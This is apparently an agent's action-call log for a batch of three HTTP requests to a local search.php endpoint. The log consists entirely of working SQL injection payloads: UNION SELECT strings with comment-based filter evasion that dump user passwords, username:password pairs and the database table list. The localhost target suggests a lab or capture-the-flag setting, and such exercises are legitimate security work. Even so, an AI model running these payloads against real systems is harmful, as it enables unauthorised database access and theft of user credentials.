# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_params_group":[{"identifier":"dump_password","params":{"form":{"username":"x\"union/**/select/**/1,password,3/**/from/**/users#"},"method":"POST","timeout":10,"url":"http://127.0.0.1:8080/search.php"},"reason":"UNION 提取 users.password（第2列回显）","tool_name":"do_http_request"},{"identifier":"dump_user_pass","params":{"form":{"username":"x\"union/**/select/**/1,concat(username,0x3a,password),3/**/from/**/users#"},"method":"POST","timeout":10,"url":"http://127.0.0.1:8080/search.php"},"reason":"UNION 提取 username:password 拼接串","tool_name":"do_http_request"},{"identifier":"dump_schema","params":{"form":{"username":"x\"union/**/select/**/1,group_concat(table_name),3/**/from/**/information_schema.tables#"},"method":"POST","timeout":10,"url":"http://127.0.0.1:8080/search.php"},"reason":"枚举库表确认 users 表存在与结构","tool_name":"do_http_request"}],"identifier":"dump_credentials_via_union"}
```

